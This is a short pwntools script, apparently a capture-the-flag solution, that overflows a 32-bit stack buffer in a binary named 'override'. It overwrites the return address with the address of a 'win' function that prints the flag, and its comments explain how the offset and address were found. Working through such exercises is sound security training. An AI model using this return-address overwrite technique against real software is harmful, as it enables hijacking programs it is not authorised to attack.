from pwn import *

# --- Configuration ---
# Set this to the server's IP and port
HOST = "127.0.0.1" 
PORT = 1337

# Use 'local' for local testing, 'remote' for the actual CTF
# Example for local: p = process('./override')
# Example for remote: p = remote(HOST, PORT)
p = remote(HOST, PORT)

# --- Exploit Parameters ---

# 1. The Offset to EIP
# This was found by sending a cyclic pattern and checking EIP in GDB.
# It takes 60 bytes of junk to fill the buffer and reach the return address.
offset_to_eip = 60

# 2. Address of the "win" function
# Found using: objdump -t override | grep restore_control_systems
# Or in gdb: p restore_control_systems
# NOTE: This address is fixed because the binary was compiled with -no-pie.
win_function_address = 0x08049206 

log.info("Starting exploit...")
log.info(f"Offset to EIP: {offset_to_eip}")
log.info(f"Address of restore_control_systems(): {hex(win_function_address)}")

# --- Building the Payload ---

# The payload consists of two parts:
# 1. Junk bytes to fill the buffer up to the return address.
# 2. The address of our target function, which will overwrite the return address.

# 'A' is a common choice for junk padding. We need 60 of them.
payload = b'A' * offset_to_eip

# We append the address of our win function.
# p32() packs the integer address into a 4-byte little-endian string,
# which is the format the 32-bit stack expects.
payload += p32(win_function_address)

log.info(f"Constructed payload ({len(payload)} bytes): {payload}")

# --- Sending the Exploit ---

# Receive the server's initial banner
print(p.recvuntil(b'> ').decode())

# Send our malicious payload
p.sendline(payload)
log.success("Payload sent!")

# --- Getting the Flag ---

# After sending the payload, the server-side program will have its
# execution flow hijacked. Instead of returning to main and printing
# "ACCESS DENIED", it will jump to restore_control_systems and print the flag.
# p.interactive() gives us a shell to see the output.
p.interactive()

# You can also just receive the output directly:
# print(p.recvall().decode())
